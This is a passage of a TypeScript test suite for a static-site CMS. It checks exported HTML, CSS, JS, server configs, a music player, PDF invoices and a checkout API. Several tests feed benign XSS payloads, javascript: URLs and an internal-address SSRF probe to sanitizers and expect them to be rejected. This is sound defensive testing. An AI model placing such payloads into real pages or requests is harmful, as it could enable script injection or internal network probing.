    assert.ok(styleCss.includes('will-change:auto'), 'Scroll reveal must release will-change after entering view');
    assert.ok(styleCss.includes('.vsl-skip-link'), 'CSS must style the skip-to-content link');
    assert.ok(styleCss.includes('rgba('), 'CSS must provide RGBA fallbacks before color-mix()');

    // Low-CPU / cross-browser JS runtime checks
    assert.ok(siteFx.includes('function each('), 'Runtime must include ES5-safe NodeList iterator');
    assert.ok(siteFx.includes('visibilitychange'), 'Runtime must pause animations on hidden tabs');
    assert.ok(siteFx.includes('runScrollJobs'), 'Runtime must coalesce scroll handlers into one rAF loop');
    assert.ok(siteFx.includes('translate3d('), 'Chart tooltips must position via GPU-composited translate3d');
    assert.ok(siteFx.includes('vsl-ticker-paused'), 'Tickers must pause when scrolled off-screen');

    // All 8 universal web server configs
    const configs = generateWebServerConfigs(state);
    const expectedFiles = [
      '.htaccess',
      'nginx.conf.sample',
      'Caddyfile',
      'web.config',
      'vercel.json',
      '_headers',
      '_redirects',
      '.nojekyll',
    ];
    for (const fname of expectedFiles) {
      assert.ok(fname in configs, `Missing web server config: ${fname}`);
      assert.ok(fname in built.files, `Static ZIP missing web server config: ${fname}`);
    }
    assert.ok(configs['.htaccess'].includes('mod_brotli') && configs['.htaccess'].includes('immutable'));
    assert.ok(configs['nginx.conf.sample'].includes('gzip_static on') && configs['nginx.conf.sample'].includes('server_tokens off'));
    assert.ok(configs['Caddyfile'].includes('encode zstd gzip') && configs['Caddyfile'].includes('immutable'));
    assert.ok(configs['web.config'].includes('urlCompression') && configs['web.config'].includes('image/avif'));
    assert.ok(configs['_headers'].includes('/assets/*') && configs['_headers'].includes('immutable'));
    const parsedVercel = JSON.parse(configs['vercel.json']);
    assert.equal(parsedVercel.cleanUrls, true, 'vercel.json must enable cleanUrls');
    assert.ok(Array.isArray(parsedVercel.headers) && parsedVercel.headers.length >= 2, 'vercel.json must define security and cache headers');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Music Player block supports 20 default backgrounds, Media Library tracks, optional radio streams, Posts & Pages export, and strict XSS/CSP safety', async () => {
  const {
    MUSIC_PLAYER_BACKGROUNDS,
    createDefaultMusicPlayerConfig,
    detectStreamProtocol,
    formatAudioTime,
    formatRemainingTime,
    normalizeMusicPlayerConfig,
    pickNextTrackIndex,
    sanitizeStreamUrl,
  } = await import('../src/utils/musicPlayer');

  assert.equal(MUSIC_PLAYER_BACKGROUNDS.length, 20, 'Must provide 20 default selectable backgrounds');
  const uniqueBgIds = new Set(MUSIC_PLAYER_BACKGROUNDS.map((b) => b.id));
  assert.equal(uniqueBgIds.size, 20, 'All 20 background preset IDs must be unique');

  assert.equal(detectStreamProtocol('https://icecast.example.org/live.ogg'), 'icecast');
  assert.equal(detectStreamProtocol('http://radio.example.org:8000/;stream.mp3'), 'shoutcast');
  assert.equal(detectStreamProtocol('https://cdn.example.org/audio/master.m3u8'), 'hls');
  assert.equal(detectStreamProtocol('rtmp://live.example.org/app/radio1'), 'rtmp');
  assert.equal(detectStreamProtocol('https://media.example.org/feed.mp3'), 'http-stream');
  assert.equal(sanitizeStreamUrl('rtmp://live.example.org/app/radio1'), 'rtmp://live.example.org/app/radio1');
  assert.equal(sanitizeStreamUrl('javascript:alert(1)'), '');
  assert.equal(sanitizeStreamUrl('//evil.example/stream.mp3'), '');

  assert.equal(formatAudioTime(16), '0:16');
  assert.equal(formatAudioTime(3661), '1:01:01');
  assert.equal(formatRemainingTime(16, 194), '-2:58');
  assert.equal(pickNextTrackIndex(2, 3, false, 'playlist', 1), 0);
  assert.equal(pickNextTrackIndex(0, 3, false, 'playlist', -1), 2);
  assert.equal(pickNextTrackIndex(1, 3, false, 'track', 1), 1);
  assert.equal(pickNextTrackIndex(2, 3, false, 'off', 1), 2);
  assert.notEqual(pickNextTrackIndex(1, 3, true, 'playlist', 1, () => 0.4), 1);

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-music-player-'));
  try {
    const store = new FlatFileCmsStore(tmpDir);
    const state = store.getState();

    const seededAudio = state.media.filter((m) => m.kind === 'audio');
    assert.ok(seededAudio.length >= 3, 'Media Library should include at least 3 seeded playable audio tracks');

    const defaultCfg = createDefaultMusicPlayerConfig(state.media);
    assert.equal(defaultCfg.mode, 'playlist');
    assert.ok(defaultCfg.tracks.length >= 3);

    const postCfg = normalizeMusicPlayerConfig(
      {
        ...defaultCfg,
        backgroundPresetId: 'amber-feather',
        widthPx: 460,
        resizable: true,
        radio: {
          enabled: true,
          stationName: 'Verselio Icecast <script>alert(1)</script>',
          streamUrl: 'https://icecast.example.org/stream.mp3',
          fallbackHttpUrl: '',
          protocol: 'icecast',
          coverUrl: '',
          genre: 'Ambient Radio',
          bitrateLabel: '192 kbps · LIVE',
          description: '24/7 Icecast ambient broadcast',
        },
      },
      state.media
    );

    const pageCfg = normalizeMusicPlayerConfig(
      {
        ...defaultCfg,
        mode: 'single',
        backgroundPresetId: 'alpine-mist',
        widthPx: 380,
        radio: {
          enabled: true,
          stationName: 'Studio RTMP Feed',
          streamUrl: 'rtmp://live.example.org/studio/main',
          fallbackHttpUrl: 'https://cdn.example.org/studio/live.m3u8',
          protocol: 'rtmp',
          coverUrl: '',
          genre: 'Live Talk',
          bitrateLabel: 'RTMP + HLS',
          description: 'Dual RTMP and browser HLS relay',
        },
      },
      state.media
    );

    const targetPost = state.posts.find((p) => p.status === 'published')!;
    const targetPage = state.pages.find((p) => p.status === 'published' && p.slug !== 'index' && !p.is404)!;
    assert.ok(targetPost && targetPage);

    targetPost.editorMode = 'blocks';
    targetPost.blocks.push({ id: 'blk-mp-post', type: 'music_player', data: { musicPlayer: postCfg } });
    targetPage.editorMode = 'blocks';
    targetPage.blocks.push({ id: 'blk-mp-page', type: 'music_player', data: { musicPlayer: pageCfg } });

    const outDir = path.join(tmpDir, 'out');
    const built = await buildStaticSiteZip(state, outDir);
    const postHtml = built.files[`posts/${targetPost.slug}.html`] || '';
    const pageHtml = built.files[`${targetPage.slug}.html`] || '';
    const css = built.files['assets/style.css'] || '';
    const fx = built.files['assets/site-fx.js'] || '';

    assert.ok(postHtml.includes('data-vsl-music-player="true"'));
    assert.ok(postHtml.includes('data-mp-seek="-10"') && postHtml.includes('data-mp-seek="10"'));
    assert.ok(postHtml.includes('data-mp-play="true"') && postHtml.includes('data-mp-prev="true"') && postHtml.includes('data-mp-next="true"'));
    assert.ok(postHtml.includes('data-mp-shuffle="true"') && postHtml.includes('data-mp-loop="true"'));
    assert.ok(postHtml.includes('data-mp-mute="true"') && postHtml.includes('data-mp-volume="true"'));
    assert.ok(postHtml.includes('data-mp-cast="true"') && postHtml.includes('data-mp-toggle-radio="true"'));
    assert.ok(postHtml.includes('data-mp-resize="true"'));
    assert.ok(postHtml.includes('../assets/media/demo-audio.wav'));
    assert.ok(!postHtml.includes('<script>alert(1)</script>'));
    assert.ok(!/on(?:click|error|load)=/i.test(postHtml));

    assert.ok(pageHtml.includes('data-vsl-music-player="true"'));
    assert.ok(pageHtml.includes('data-mp-tone="light"'));
    assert.ok(pageHtml.includes('assets/media/demo-audio.wav'));
    assert.ok(pageHtml.includes('rtmp://live.example.org/studio/main'));

    assert.ok(fs.existsSync(path.join(outDir, 'assets', 'media', 'demo-audio.wav')));
    assert.ok(fs.existsSync(path.join(outDir, 'assets', 'media', 'demo-audio-2.wav')));
    assert.ok(fs.existsSync(path.join(outDir, 'assets', 'media', 'demo-audio-3.wav')));

    assert.ok(css.includes('.vsl-mp-shell') && css.includes('.vsl-mp-transport'));
    assert.ok(fx.includes('data-vsl-music-player') && fx.includes('ResizeObserver'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('All 9 new blocks render safely in HTML5 with QR studio, 10 Asset Ticker designs, Layout Grid, and Resizable Frame', async () => {
  const {
    createDefaultCtaButton,
    createDefaultHrSeparator,
    createDefaultLayoutGrid,
    createDefaultResizableBox,
    createDefaultResponsiveEmbed,
    createDefaultShareButtons,
    createDefaultSocialEmbed,
    isSafeHttpEmbedUrl,
    sanitizeCustomHeadHtml,
  } = await import('../src/utils/advancedBlocks');
  const { createDefaultQrCodeConfig, renderQrCodeSvg } = await import('../src/utils/qrStudio');
  const {
    ASSET_TICKER_DESIGNS,
    createDefaultAssetTickerConfig,
    computeAthDrawdownPct,
    computeMarketRegime,
  } = await import('../src/utils/assetTicker');

  // 20 distinct Bank & Crypto Asset Ticker designs
  assert.equal(ASSET_TICKER_DESIGNS.length, 20, 'Must provide exactly 20 customizable Asset Ticker designs');
  const tickerCfg = createDefaultAssetTickerConfig();
  assert.ok(tickerCfg.assets.some((a) => a.category === 'crypto'), 'Must include crypto assets');
  assert.ok(tickerCfg.assets.some((a) => a.category === 'bank-stablecoin'), 'Must include bank-issued stablecoins');
  assert.ok(tickerCfg.assets.some((a) => a.category === 'bank-equity'), 'Must include traditional bank equities');
  const drawdown = computeAthDrawdownPct(80, 100);
  assert.equal(drawdown, -20);
  assert.equal(computeMarketRegime(tickerCfg.assets[0].priceUsd, tickerCfg.assets[0].athUsd, tickerCfg.assets[0].change24hPct), 'bull');

  // Real scannable QR SVG generation + auto-ECC upgrade when logo present
  const qrWithLogo = {
    ...createDefaultQrCodeConfig(),
    payloadType: 'wifi' as const,
    wifiSsid: 'VerselioStudio',
    wifiPassword: 'secret-pass',
    errorCorrection: 'L' as const,
    logoUrl: '/assets/logo.png',
    animation: 'scan-laser' as const,
  };
  const qrRes = renderQrCodeSvg(qrWithLogo);
  assert.ok(qrRes.svg.startsWith('<svg') && qrRes.svg.includes('</svg>'));
  assert.equal(qrRes.errorCorrection, 'H', 'QR with center logo must automatically upgrade ECC to H');
  assert.ok(qrRes.payload.startsWith('WIFI:'));

  // Embed URL SSRF / javascript: safety
  assert.equal(isSafeHttpEmbedUrl('javascript:alert(1)'), false);
  assert.equal(isSafeHttpEmbedUrl('http://127.0.0.1:8080/secret'), false);
  assert.equal(isSafeHttpEmbedUrl('https://www.youtube.com/embed/dQw4w9WgXcQ'), true);

  // Custom <head> HTML sanitization
  const headReport = sanitizeCustomHeadHtml(`
    <meta name="author" content="Verselio" />
    <link rel="preconnect" href="https://fonts.googleapis.com" />
    <script type="application/ld+json">{"@context":"https://schema.org","@type":"WebSite"}</script>
    <script>alert('xss')</script>
    <img src=x onerror=alert(1) />
  `);
  assert.ok(headReport.sanitized.includes('<meta name="author"'));
  assert.ok(headReport.sanitized.includes('application/ld+json'));
  assert.ok(!headReport.sanitized.includes("alert('xss')"));
  assert.ok(!headReport.sanitized.includes('onerror'));
  assert.ok(headReport.blockedLines.length >= 1);

  // Render all 9 blocks + blockFrame
  const html = renderBlocksToStaticHtml([
    { id: 'b-hr', type: 'hr_separator', data: { hrSeparator: { ...createDefaultHrSeparator(), style: 'ornament', label: 'Section II' } } },
    { id: 'b-emb', type: 'responsive_embed', data: { responsiveEmbed: { ...createDefaultResponsiveEmbed(), url: 'https://www.youtube.com/embed/dQw4w9WgXcQ', title: 'Demo Video' } } },
    { id: 'b-soc', type: 'social_embed', data: { socialEmbed: { ...createDefaultSocialEmbed(), url: 'https://youtu.be/dQw4w9WgXcQ', platform: 'youtube' } } },
    { id: 'b-cta', type: 'cta_button', data: { ctaButton: { ...createDefaultCtaButton(), label: 'Launch Studio', url: 'https://verselio.example', is3D: true, animation: 'shimmer' }, blockFrame: { enabled: true, widthPct: 80, maxWidthPx: 720, minHeightPx: 120, align: 'center', interactiveResize: true } } },
    { id: 'b-shr', type: 'share_buttons', data: { shareButtons: createDefaultShareButtons() } },
    { id: 'b-qr', type: 'qr_code', data: { qrCode: qrWithLogo } },
    { id: 'b-grid', type: 'layout_grid', data: { layoutGrid: createDefaultLayoutGrid() } },
    { id: 'b-rbox', type: 'resizable_box', data: { resizableBox: createDefaultResizableBox() } },
    { id: 'b-at', type: 'asset_ticker', data: { assetTicker: { ...tickerCfg, design: 'bloomberg-terminal' } } },
  ]);

  assert.ok(html.includes('vsl-hr-ornament') && html.includes('Section II'));
  assert.ok(html.includes('vsl-embed-frame') && html.includes('youtube.com/embed'));
  assert.ok(html.includes('youtube-nocookie.com/embed/dQw4w9WgXcQ'));
  assert.ok(html.includes('vsl-cta-btn') && html.includes('is-3d') && html.includes('vsl-block-frame'));
  assert.ok(html.includes('data-vsl-share-bar="true"') && html.includes('data-vsl-share-copy="true"'));
  assert.ok(html.includes('data-vsl-qr-card="true"') && html.includes('vsl-qr-scan-beam'));
  assert.ok(html.includes('vsl-layout-grid') && html.includes('vsl-grid-col'));
  assert.ok(html.includes('vsl-resizable-box') && html.includes('data-vsl-resize-handle="true"'));
  assert.ok(html.includes('data-vsl-asset-ticker="true"') && html.includes('vsl-at-design-bloomberg-terminal') && html.includes('BULL'));
});

test('Pre-Export Tree-Shaking Optimizer strips disabled plugins/unused blocks and exports Scroll Progress, Custom Head HTML & Ticker Auto-Hide', async () => {
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');
  const { TICKER_PLUGIN_ID, TOP_TO_PAGE_PLUGIN_ID, POPUP_PLUGIN_ID } = await import('../src/utils/sitePlugins');
  const { createDefaultAssetTickerConfig } = await import('../src/utils/assetTicker');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-treeshake-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const state = cms.getState();

    // Heavy state: enable all plugins, scroll progress, custom head HTML, and add asset_ticker block
    state.siteSettings.scrollProgressEnabled = true;
    state.siteSettings.scrollProgressPosition = 'bottom';
    state.siteSettings.scrollProgressShowPercent = true;
    state.siteSettings.customHeadHtml = '<meta name="x-verselio-test" content="ok" /><script>alert(9)</script>';
    for (const plg of state.plugins) {
      plg.enabled = true;
      if (plg.id === TICKER_PLUGIN_ID) {
        plg.config = {
          ...(plg.config || {}),
          autoHideEnabled: true,
          autoHideAfterSec: 12,
          autoHideOnScroll: true,
          allowDismiss: true,
        };
      }
    }
    const pubPost = state.posts.find((p) => p.status === 'published')!;
    pubPost.editorMode = 'blocks';
    pubPost.blocks.push({
      id: 'blk-at-ts',
      type: 'asset_ticker',
      data: { assetTicker: createDefaultAssetTickerConfig() },
    });

    const fullAudit = analyzeExportFeatures(state);
    assert.equal(fullAudit.hasTickerPlugin, true);
    assert.equal(fullAudit.hasAssetTicker, true);
    assert.equal(fullAudit.hasScrollProgressBar, true);

    const fullBuild = await buildStaticSiteZip(state);
    const fullIndex = fullBuild.files['index.html'] || '';
    const fullCss = fullBuild.files['assets/style.css'] || '';
    const fullJs = fullBuild.files['assets/site-fx.js'] || '';

    assert.ok(fullIndex.includes('name="x-verselio-test"'), 'Safe custom head meta must be injected');
    assert.ok(!fullIndex.includes('alert(9)'), 'Unsafe script inside customHeadHtml must be stripped');
    assert.ok(fullIndex.includes('vsl-scroll-progress is-bottom') && fullIndex.includes('vsl-scroll-pct'));
    assert.ok(fullIndex.includes('data-autohide-sec="12"') && fullIndex.includes('data-autohide-scroll="true"') && fullIndex.includes('data-vsl-ticker-close="true"'));
    assert.ok(fullCss.includes('.vsl-asset-ticker') && fullJs.includes('data-vsl-asset-ticker'));

    // Lean state: disable all plugins, scroll progress, and remove asset_ticker
    state.siteSettings.scrollProgressEnabled = false;
    for (const t of state.themes) {
      if (t.scrollEffects) t.scrollEffects.progressBar = false;
    }
    for (const plg of state.plugins) {
      if ([TICKER_PLUGIN_ID, TOP_TO_PAGE_PLUGIN_ID, POPUP_PLUGIN_ID].includes(plg.id)) {
        plg.enabled = false;
      }
    }
    pubPost.blocks = pubPost.blocks.filter((b) => b.type !== 'asset_ticker');

    const leanAudit = analyzeExportFeatures(state);
    assert.equal(leanAudit.hasTickerPlugin, false);
    assert.equal(leanAudit.hasPopupPlugin, false);
    assert.equal(leanAudit.hasTopToPagePlugin, false);
    assert.equal(leanAudit.hasAssetTicker, false);
    assert.ok(leanAudit.estimatedSavedBytes > 0);

    const leanBuild = await buildStaticSiteZip(state);
    const leanCss = leanBuild.files['assets/style.css'] || '';
    const leanJs = leanBuild.files['assets/site-fx.js'] || '';

    assert.ok(!leanCss.includes('.vsl-asset-ticker'), 'Unused asset_ticker CSS must be stripped');
    assert.ok(!leanJs.includes('data-vsl-asset-ticker'), 'Unused asset_ticker JS must be stripped');
    assert.ok(!leanJs.includes('data-vsl-ticker'), 'Disabled Ticker plugin JS must be stripped');
    assert.ok(!leanJs.includes('data-vsl-top-page'), 'Disabled Top-to-Page plugin JS must be stripped');
    assert.ok(leanCss.length < fullCss.length, 'Lean CSS bundle must be smaller than full CSS bundle');
    assert.ok(leanJs.length < fullJs.length, 'Lean JS bundle must be smaller than full JS bundle');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('PDF 1.4 Invoice generator and Digital Product Checkout produce valid PDF bytes and instant download links', async () => {
  const { generateInvoicePdfBytes, formatInvoiceNumber } = await import('../src/utils/invoicePdf');
  const sampleOrder = {
    id: 'VSL-9001',
    createdAt: '2026-12-14T10:00:00.000Z',
    customerName: 'Claire Laurent',
    customerEmail: 'claire@studio.example',
    customerPhone: '+33 1 42 68 53 00',
    customerCompany: 'Atelier Nord SAS',
    customerVat: 'FR12345678901',
    shippingAddress: '42 Rue de Rivoli, 75001 Paris, France',
    items: [
      {
        productId: 'prod-pqc-handbook',
        title: 'Post-Quantum Static Web Handbook',
        size: 'Digital PDF',
        option: 'Signed',
        quantity: 1,
        unitPrice: 28,
        isDigital: true,
      },
    ],
    subtotal: 28,
    discount: 0,
    total: 28,
    currency: 'USD',
    gateway: 'Stripe',
    paymentReference: 'PAY-STR-123456',
    status: 'paid' as const,
  };
  const invoiceNumber = formatInvoiceNumber(sampleOrder);
  const pdfBytes = generateInvoicePdfBytes(
    { ...sampleOrder, invoiceNumber },
    { siteName: 'Verselio Studio' }
  );

  const pdfStr = Buffer.from(pdfBytes).toString('latin1');
  assert.ok(pdfStr.startsWith('%PDF-1.4\n'), 'Invoice must begin with valid PDF 1.4 header');
  assert.ok(pdfStr.includes('%%EOF'), 'Invoice must terminate with %%EOF marker');
  assert.ok(pdfStr.includes('Claire Laurent') && pdfStr.includes('Atelier Nord SAS') && pdfStr.includes('FR12345678901'));
  assert.ok(pdfStr.includes('Post-Quantum Static Web Handbook'));

  // Verify digital checkout via API returns invoiceNumber + digitalDownloads & serves PDF invoice
  const { startVerselioServer } = await import('./verselioServer');
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-digital-checkout-'));
  let srv: Awaited<ReturnType<typeof startVerselioServer>> | null = null;
  try {
    srv = await startVerselioServer({
      dataDir: tmpDir,
      port: 0,
      host: '127.0.0.1',
      fallbackToRandomPort: true,
      isDesktopApp: true,
    });
    const base = srv.url;
    const checkoutRes = await fetch(`${base}/api/store/checkout`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        items: [{ productId: 'prod-pqc-handbook', size: 'DRM-Free PDF + EPUB', option: 'Instant Download', quantity: 1 }],
        customerName: 'Claire Laurent',
        customerEmail: 'claire@studio.example',
        customerPhone: '+33 1 42 68 53 00',
        customerCompany: 'Atelier Nord SAS',
        customerVat: 'FR12345678901',
        shippingAddress: '42 Rue de Rivoli, 75001 Paris, France',
        gatewayId: 'stripe',
        paymentMethodDetail: 'Visa •••• 4242',
      }),
    });
    assert.equal(checkoutRes.status, 201);
    const data = (await checkoutRes.json()) as {
      order: { id: string; invoiceNumber: string; paymentReference: string; digitalDownloads?: Array<{ downloadUrl: string; title: string }> };
    };
    assert.ok(data.order.invoiceNumber.startsWith('INV-'));
    assert.ok(Array.isArray(data.order.digitalDownloads) && data.order.digitalDownloads.length === 1);

    // Download invoice PDF using paymentReference authorization
    const invRes = await fetch(
      `${base}/api/store/orders/${encodeURIComponent(data.order.id)}/invoice.pdf?ref=${encodeURIComponent(data.order.paymentReference)}`
    );
    assert.equal(invRes.status, 200);
    assert.ok((invRes.headers.get('content-type') || '').includes('application/pdf'));
    const invBuf = Buffer.from(await invRes.arrayBuffer()).toString('latin1');
    assert.ok(invBuf.startsWith('%PDF-1.4') && invBuf.includes('Atelier Nord SAS'));

    // Download digital item using verified download link
    const dlRes = await fetch(`${base}${data.order.digitalDownloads![0].downloadUrl}`);
    assert.equal(dlRes.status, 200);
    const dlText = await dlRes.text();
    assert.ok(dlText.length > 40, 'Digital download should return non-empty file payload');
  } finally {
    if (srv) await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Asset Ticker supports Ticker/ISO-10383 MIC lookup, curated groups, and all 7 historical chart periods (24H..MAX)', async () => {
  const {
    ASSET_HISTORY_PERIODS,
    ASSET_INSTRUMENT_CATALOG,
    ASSET_TICKER_GROUPS,
    createDefaultAssetTickerConfig,
    getAssetHistorySeries,
    renderAssetHistoryChartSvg,
    searchInstrumentCatalog,
  } = await import('../src/utils/assetTicker');

  assert.deepEqual([...ASSET_HISTORY_PERIODS], ['24H', '7D', '1M', '3M', 'YTD', '1Y', 'MAX']);
  assert.ok(ASSET_INSTRUMENT_CATALOG.length >= 20, 'Catalog should include global crypto, stablecoin, and bank equity instruments');
  assert.ok(ASSET_TICKER_GROUPS.length >= 5, 'Should offer curated multi-asset groups');

  const nyseHits = searchInstrumentCatalog('XNYS');
  assert.ok(nyseHits.length >= 3 && nyseHits.every((x) => x.mic === 'XNYS'), 'MIC search for XNYS must match NYSE banks');
  const parisHits = searchInstrumentCatalog('XPAR');
  assert.ok(parisHits.some((x) => x.symbol === 'BNP.PA'), 'MIC search for XPAR must find BNP Paribas');
  const btcHits = searchInstrumentCatalog('BTC');
  assert.ok(btcHits.some((x) => x.symbol === 'BTC' && x.category === 'crypto' && x.mic === ''));

  const cfg = createDefaultAssetTickerConfig();
  for (const period of ASSET_HISTORY_PERIODS) {
    const series = getAssetHistorySeries(cfg.assets[0], period);
    assert.ok(series.values.length >= 8, `Period ${period} must produce chart points`);
    assert.ok(series.high >= series.low, `Period ${period} high must be >= low`);
    const svg = renderAssetHistoryChartSvg(cfg.assets[0], period, '#2563eb', false);
    assert.ok(svg.includes('<svg') && svg.includes('<path d="M ') && svg.includes(' C '), `Period ${period} must render valid smooth SVG graph`);
  }

  const html = renderBlocksToStaticHtml([
    {
      id: 'blk-at-hist',
      type: 'asset_ticker',
      data: { assetTicker: { ...cfg, showHistoricalChart: true, defaultPeriod: '1Y' } },
    },
  ]);
  assert.ok(html.includes('vsl-at-mic'), 'Rendered ticker must show ISO 10383 MIC badge');
  assert.ok(html.includes('data-at-chart-box="true"'), 'Rendered ticker must include historical chart container');
  assert.ok(html.includes('vsl-at-history-data'), 'Rendered ticker must embed historical period series JSON');
  for (const period of ASSET_HISTORY_PERIODS) {
    assert.ok(html.includes(`data-at-period="${period}"`), `Rendered ticker must include ${period} selector button`);
  }
});

test('CTA Button 24-icon set and Share Buttons transparent pill SVG logos render cleanly with custom opacity', async () => {
  const { CTA_ICON_OPTIONS, SHARE_NETWORK_SVGS, createDefaultCtaButton, createDefaultShareButtons } = await import(
    '../src/utils/advancedBlocks'
  );
  assert.ok(CTA_ICON_OPTIONS.length >= 20, 'CTA button must offer a rich curated icon set');
  assert.ok(Object.keys(SHARE_NETWORK_SVGS).length >= 10, 'Every share network must have an inline SVG logo');

  const html = renderBlocksToStaticHtml([
    {
      id: 'blk-cta-icon',
      type: 'cta_button',
      data: {
        ctaButton: {
          ...createDefaultCtaButton(),
          label: 'Launch Studio',
          icon: 'rocket',
          iconPosition: 'left',
        },
      },
    },
    {
      id: 'blk-share-pill',
      type: 'share_buttons',
      data: {
        shareButtons: {
          ...createDefaultShareButtons(),
          transparentPillLogo: true,
          pillOpacityPct: 24,
        },
      },
    },
  ]);

  assert.ok(html.includes('vsl-cta-icon') && html.includes('<svg'), 'CTA button must render SVG icon');
  assert.ok(html.indexOf('vsl-cta-icon') < html.indexOf('Launch Studio'), 'Left icon position must precede label');
  assert.ok(html.includes('is-transparent-pill'), 'Share buttons must render transparent pills');
  assert.ok(html.includes('--vsl-share-pill-alpha:0.24'), 'Share buttons must apply configured pill opacity');
  assert.ok(html.includes('vsl-share-logo') && html.includes('<svg'), 'Share buttons must embed crisp SVG network logos');
});

test('Flickity Slider, Infinite Scroll (with paywall custom/default picture), Tabs (hide/show), and Packery Draggable Masonry export cleanly and tree-shake accurately', async () => {
  const {
    DEFAULT_PAYWALL_ILLUSTRATION_DATA_URI,
    createDefaultFlickitySlider,
    createDefaultInfiniteScroll,
    createDefaultPollBlock,
    createDefaultTabsBlock,
    POLL_DESIGNS,
  } = await import('../src/utils/interactiveBlocks');
  const { analyzeExportFeatures } = await import('../src/utils/exportAnalyzer');

  assert.equal(POLL_DESIGNS.length, 20, 'Poll block must include 20 customizable designs');

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'verselio-new-blocks-'));
  try {
    const cms = new FlatFileCmsStore(tmpDir);
    const baseState = cms.getState();

    // Baseline seed site does NOT use the 5 new modules -> tree-shaker must omit all 5
    const baselineManifest = analyzeExportFeatures(baseState);
    assert.equal(baselineManifest.hasFlickitySlider, false);
    assert.equal(baselineManifest.hasInfiniteScroll, false);
    assert.equal(baselineManifest.hasTabsBlock, false);
    assert.equal(baselineManifest.hasPackeryMasonry, false);
    assert.equal(baselineManifest.hasPollBlock, false);

    // Add a published showcase page containing all new blocks
    cms.updateState((s) => {
      s.pages.push({
        id: 'page-interactive-showcase',
        type: 'page',
        title: 'Interactive Blocks Showcase',
        slug: 'interactive-showcase',
        monthFolder: '2026-12',
        status: 'published',
        excerpt: 'Showcase of Flickity, Infinite Scroll, Tabs, Packery Masonry, and Polls.',
        editorMode: 'blocks',
        contentMarkdown: '',
        contentHtml: '',
        blocks: [
          {
            id: 'blk-flk',
            type: 'flickity_slider',
            data: {
              flickitySlider: {
                ...createDefaultFlickitySlider(s.media),
                title: 'Studio Carousel',
                selectorStyle: 'bars',
                selectorPosition: 'bottom-inside',
                parallax: true,
                groupCells: 2,
                autoPlayMs: 3200,
              },
            },
          },
          {
            id: 'blk-inf',
            type: 'infinite_scroll',
            data: {
              infiniteScroll: {
                ...createDefaultInfiniteScroll(),
                postsPerBatch: 1,
                paywallHeading: 'Subscriber Deep Dive Required',
              },
            },
          },
          {
            id: 'blk-tabs',
            type: 'tabs',
            data: {
              tabsBlock: {
                ...createDefaultTabsBlock(),
                heading: 'Specification Tabs',
                layout: 'pills',
                visibilityMode: 'hidden-until-selected',
              },
            },
          },
          {
            id: 'blk-packery',
            type: 'grid_mosaic',
            data: {
              mosaicColumns: 3,
              mosaicGapPx: 12,
              mosaicRowHeightPx: 160,
              mosaicDraggableMasonry: true,
              mosaicAllowVisitorDrag: true,
              mosaicStampFirst: true,
              mosaicTiles: [
                { id: 't1', url: s.media[0].url, alt: 'Tile 1', caption: 'Pinned First', colSpan: 2, rowSpan: 1 },
                { id: 't2', url: s.media[1].url, alt: 'Tile 2', caption: 'Tile Two', colSpan: 1, rowSpan: 1 },
                { id: 't3', url: s.media[2].url, alt: 'Tile 3', caption: 'Tile Three', colSpan: 1, rowSpan: 1 },
              ],
            },
          },
          {
            id: 'blk-poll',
            type: 'poll',
            data: {
              pollBlock: {
                ...createDefaultPollBlock('poll-showcase-1'),
                design: 'midnight-glass',
                icon: 'trophy',
              },
            },
          },
        ],
        heroImage: '',
        categoryIds: [],
        tags: [],
        authorId: s.authors[0].id,
        blueprintId: 'bp-standard-page',
        customFields: {},
        seo: { metaTitle: 'Showcase', metaDescription: '', canonicalUrl: '', noIndex: false, ogImage: '', focusKeyword: '' },
        workflow: { preCommitRewriteRule: 'none', revalidateOnPublish: true, notifyWebhookUrl: '' },
        revisions: [],
        revisionCounter: 1,
        parentId: null,
        order: 99,
        template: 'default',
        createdAt: new Date().toISOString(),
        updatedAt: new Date().toISOString(),
        views: 0,
      });
    });

    const enrichedState = cms.getState();
    const manifest = analyzeExportFeatures(enrichedState);
    assert.equal(manifest.hasFlickitySlider, true);
    assert.equal(manifest.hasInfiniteScroll, true);
    assert.equal(manifest.hasTabsBlock, true);
    assert.equal(manifest.hasPackeryMasonry, true);
    assert.equal(manifest.hasPollBlock, true);

    const { zipBuffer } = await buildStaticSiteZip(enrichedState);
    const zip = await JSZip.loadAsync(zipBuffer);
    const pageHtml = (await zip.file('interactive-showcase.html')?.async('string')) || '';
    const styleCss = (await zip.file('assets/style.css')?.async('string')) || '';
    const runtimeJs = (await zip.file('assets/site-fx.js')?.async('string')) || '';

    assert.ok(pageHtml.includes('data-vsl-flickity="true"') && pageHtml.includes('is-style-bars') && pageHtml.includes('has-parallax'));
    assert.ok(pageHtml.includes('data-vsl-infinite-scroll="true"') && pageHtml.includes('Subscriber Deep Dive Required'));
    // Seed state has post-pq-flatfile with paywall.enabled=true -> payload must embed paywall image & paywalled=true
    assert.ok(pageHtml.includes('"paywalled":true') && pageHtml.includes(DEFAULT_PAYWALL_ILLUSTRATION_DATA_URI.slice(0, 48)));
    assert.ok(pageHtml.includes('data-vsl-tabs="true"') && pageHtml.includes('data-tabs-mode="hidden-until-selected"'));
    assert.ok(pageHtml.includes('data-vsl-packery="true"') && pageHtml.includes('data-packery-stamp="true"'));
    assert.ok(pageHtml.includes('data-vsl-poll="true"') && pageHtml.includes('vsl-poll-design-midnight-glass'));
    assert.ok(styleCss.includes('vsl-tree-shaken:v6') && styleCss.includes('.vsl-flickity') && styleCss.includes('.vsl-poll-design-split-visual'));
    assert.ok(runtimeJs.includes('vsl-tree-shaken:v6') && runtimeJs.includes('data-vsl-flickity') && runtimeJs.includes('/api/polls/'));
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Interactive Poll API enforces one unique vote per IP, persists in encrypted vault, and never leaks voter IPs or hashes', async () => {
